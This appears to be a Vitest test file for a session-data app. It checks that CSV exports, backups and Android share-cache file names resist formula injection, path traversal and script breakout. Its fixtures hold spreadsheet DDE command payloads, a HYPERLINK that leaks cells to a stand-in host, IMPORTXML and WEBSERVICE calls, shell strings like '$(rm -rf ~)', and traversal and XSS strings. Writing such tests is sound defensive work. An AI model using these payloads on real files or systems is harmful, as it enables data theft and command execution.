import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import Papa from 'papaparse';
import { buildSessionsCsv, sessionsCsvFileName } from '../../session-csv';
import { backupFileText, createBackup, parseBackup } from '../../backup';
import type { CustomGoalType, SessionData } from '../../types';

// Penetration-style tests for what the app writes out: the session CSV (opened in Excel, Numbers or Sheets, often
// by someone other than the person who typed the data), backups, and the file names exports are saved under.
// hostile-imports.test.ts and session-csv.test.ts check the Session Notes column; these put a formula in every
// column a user, an imported file or a restored backup can fill, and check none reaches a spreadsheet as a formula.

// Mocked so saveTextFile takes its Android path, where the file name becomes a path in the app's cache.
const fsCalls = vi.hoisted(() => ({ written: [] as string[], deleted: [] as string[] }));
vi.mock('@capacitor/core', () => ({ Capacitor: { isNativePlatform: () => true } }));
vi.mock('@capacitor/filesystem', () => ({
  Directory: { Cache: 'CACHE' },
  Encoding: { UTF8: 'utf8' },
  Filesystem: {
    mkdir: async () => {},
    writeFile: async ({ path }: { path: string }) => { fsCalls.written.push(path); return { uri: `file:///cache/${path}` }; },
    deleteFile: async ({ path }: { path: string }) => { fsCalls.deleted.push(path); },
  },
}));
vi.mock('@capacitor/share', () => ({ Share: { share: async () => ({}) } }));

import { saveTextFile, SHARE_CACHE_DIR } from '../../save-file';

/**
 * Formula payloads from the OWASP CSV injection list and published DDE exploits, including the whitespace and
 * control characters spreadsheets skip before deciding a cell is a formula.
 */
const FORMULAS = [
  '=HYPERLINK("https://example.invalid/?leak="&A2&B2,"Click for details")',
  "=cmd|' /C calc'!A0",
  "@SUM(1+1)*cmd|' /C calc'!A0",
  "+1+cmd|' /C calc'!A0",
  "-2+3+cmd|' /C calc'!A0",
  '=1+1',
  '+1',
  '@A1',
  '-A1',
  '\t=1+1',
  '\r=1+1',
  ' =1+1',
  '  \t@SUM(A1)',
  '=IMPORTXML(CONCAT("https://example.invalid/?",A2),"//a")',
  '=WEBSERVICE("https://example.invalid/")',
  "=DDE(\"cmd\";\"/C calc\";\"__DdeLink_60_870516294\")",
];

/** Whether a cell would be read as a formula: a starter, possibly after spaces or tabs, that isn't a plain number. */
function isFormula(cell: string): boolean {
  if (/^\s*-?\d+(?:\.\d+)?\s*$/.test(cell)) return false;
  return /^[\t\r ]*[=+\-@]/.test(cell) || /^[\t\r]/.test(cell);
}

function cellsOf(csv: string): string[][] {
  return Papa.parse<string[]>(csv, { skipEmptyLines: true }).data;
}

const NOW = new Date('2026-10-10T00:00:00Z');

/** One session per payload, with the payload in every text field a session can hold. */
function hostileSessions(): SessionData[] {
  const customType = {
    id: '=1+1', version: 1, name: '=HYPERLINK("x")', color: '#123456', kind: 'counter', counter: { label: '@SUM(1)', perMinute: false },
    direction: 'increase', extras: { promptLevel: false, notes: true }, createdAt: '2026-01-01T00:00:00.000Z',
  } as CustomGoalType;
  return FORMULAS.map((f, i) => ({
    sessionId: i === 0 ? f : `s${i}`, studentId: i === 1 ? f : 'st1', studentName: f, date: '2026-10-05', time: f, endTime: f,
    activity: f, notes: f,
    goals: [
      { goalId: f, goalName: f, goalType: 'ARTICULATION', data: { correct: 3, targetSound: f, wordList: f, [f]: f, list: [f], nested: { k: f } } },
      { goalId: `c${i}`, goalName: f, goalType: 'CUSTOM', data: { count: 2, notes: f } },
    ],
    originalGoalHeaders: [{ id: `c${i}`, name: f, type: 'CUSTOM', customType, smartGoal: f }],
  }) as unknown as SessionData);
}

describe('session CSV export: formula injection in every column', () => {
  it('writes no cell a spreadsheet would run, in any column of the identified export', () => {
    const { csv } = buildSessionsCsv(hostileSessions(), 'Sam', {}, NOW);
    const cells = cellsOf(csv);
    expect(cells.length).toBeGreaterThan(FORMULAS.length);
    const formulas = cells.flatMap((row, r) => row.map((cell, c) => ({ cell, at: `${r}:${cells[0][c]}` }))).filter(({ cell }) => isFormula(cell));
    expect(formulas).toEqual([]);
    // The payloads did reach the file (escaped with a leading apostrophe), so the check above checked something.
    const notes = cells[0].indexOf('Session Notes');
    expect(cells.slice(1).map(r => r[notes])).toEqual(expect.arrayContaining(FORMULAS.map(f => `'${f}`)));
  });

  it('writes no formula in the header row, even from data keys that are formulas', () => {
    const { csv } = buildSessionsCsv(hostileSessions(), 'Sam', {}, NOW);
    const [header] = cellsOf(csv);
    expect(header.filter(isFormula)).toEqual([]);
    expect(header.some(h => h.startsWith('Goal Data: =') && h.includes('cmd|'))).toBe(true);
  });

  it('writes no text at all, formula or not, in the de-identified export', () => {
    const { csv, fileName } = buildSessionsCsv(hostileSessions(), '=1+1', { deidentified: true }, NOW);
    const cells = cellsOf(csv);
    const body = cells.slice(1).flat();
    expect(body.filter(isFormula)).toEqual([]);
    expect(fileName).toBe('sessions_deidentified_2026-10-09.csv');
    // Ids and times are kept (escaped); names, notes, activity and every string goal value are gone.
    const [header, ...rows] = cells;
    expect(header).not.toEqual(expect.arrayContaining(['Student Name', 'Session Notes', 'Activity', 'Goal Name', 'Custom Goal Type']));
    const kept = new Set(['Session ID', 'Student ID', 'Goal ID', 'Start Time', 'End Time']);
    const free = rows.flatMap(row => row.filter((_, c) => !kept.has(header[c])));
    expect(free.filter(cell => !/^(?:-?\d+(?:\.\d+)?|Oct 5, 2026|Held|ARTICULATION|CUSTOM|)$/.test(cell))).toEqual([]);
  });

  it('keeps plain negative numbers as numbers (a GAS level of -2) while escaping lookalikes', () => {
    const session = { ...hostileSessions()[2], sessionId: 'n', goals: [{ goalId: 'g', goalName: 'GAS', goalType: 'GOAL_ATTAINMENT_SCALE', data: { gasLevel: -2, note: '-2+3', neg: '-1.5', exp: '-1e3' } }] } as unknown as SessionData;
    const cells = cellsOf(buildSessionsCsv([session], 'x', {}, NOW).csv);
    const value = (col: string) => cells[1][cells[0].indexOf(col)];
    expect(value('Goal Data: gas Level')).toBe('-2');
    expect(value('Goal Data: neg')).toBe('-1.5');
    expect(value('Goal Data: note')).toBe("'-2+3");
    expect(value('Goal Data: exp')).toBe("'-1e3");
  });

  it('cannot break out of a cell with quotes, commas or line breaks', () => {
    const session = { ...hostileSessions()[0], sessionId: 'q', notes: 'a","=1+1\n=2+2\r\n",b', activity: '"\n=HYPERLINK("x")' } as SessionData;
    const cells = cellsOf(buildSessionsCsv([session], 'x', {}, NOW).csv);
    const notes = cells[0].indexOf('Session Notes');
    expect(cells.every(row => row.length === cells[0].length)).toBe(true);
    expect(cells[1][notes]).toBe('a","=1+1\n=2+2\r\n",b');
    expect(cells.flat().filter(isFormula)).toEqual([]);
  });
});

describe('export file names', () => {
  it('keeps path and shell characters out of the session CSV name, whatever the student is called', () => {
    for (const name of ['../../.ssh/authorized_keys', '..\\..\\x', '$(rm -rf ~)', '`id`', '<img src=x onerror=alert(1)>', '%2e%2e%2f', 'CON', '‮cod.exe']) {
      expect(sessionsCsvFileName(name, {}, NOW), name).toMatch(/^sessions_[a-z0-9_]*_2026-10-10\.csv$/);
    }
  });

  describe('saving in the Android app, where the name becomes a path in the share cache', () => {
    beforeEach(() => { fsCalls.written.length = 0; fsCalls.deleted.length = 0; });
    afterEach(() => { fsCalls.written.length = 0; });

    it('writes every file directly inside the share cache folder, never above or beside it', async () => {
      const names = ['../../files/ascended.db', '..', '.', '...', '/data/data/app/x', 'a/../../b', '..\\..\\x', '%2e%2e/x', 'shares/../../x', '.hidden', 'a:b*c?d"e<f>g|h'];
      for (const name of names) await saveTextFile(name, 'x', 'text/plain');
      expect(fsCalls.written).toHaveLength(names.length);
      for (const path of fsCalls.written) {
        expect(path.startsWith(`${SHARE_CACHE_DIR}/`), path).toBe(true);
        const file = path.slice(SHARE_CACHE_DIR.length + 1);
        expect(file, path).not.toMatch(/[/\\:*?"<>|%]/);
        expect(file.startsWith('.'), path).toBe(false);
        expect(file.length, path).toBeGreaterThan(0);
      }
      // And each one is deleted again after sharing.
      expect(fsCalls.deleted).toEqual(fsCalls.written);
    });
  });
});

describe('backup export', () => {
  it('writes script and formula payloads as JSON text that restores byte for byte', async () => {
    const sessions = hostileSessions();
    const nasty = '</script><script>alert(1)</script>  \u0000"\\';
    const text = await backupFileText(createBackup({
      students: [{ id: 'st1', name: nasty, goals: [], createdAt: '2026-01-01T00:00:00.000Z' }] as never,
      goalTemplates: [],
      sessions,
    }));
    const restored = parseBackup(text);
    expect(restored.data.students[0].name).toBe(nasty);
    expect(restored.data.sessions.map(s => s.notes)).toEqual(sessions.map(s => s.notes));
    expect(restored.droppedRecords).toEqual([]);
  });
});
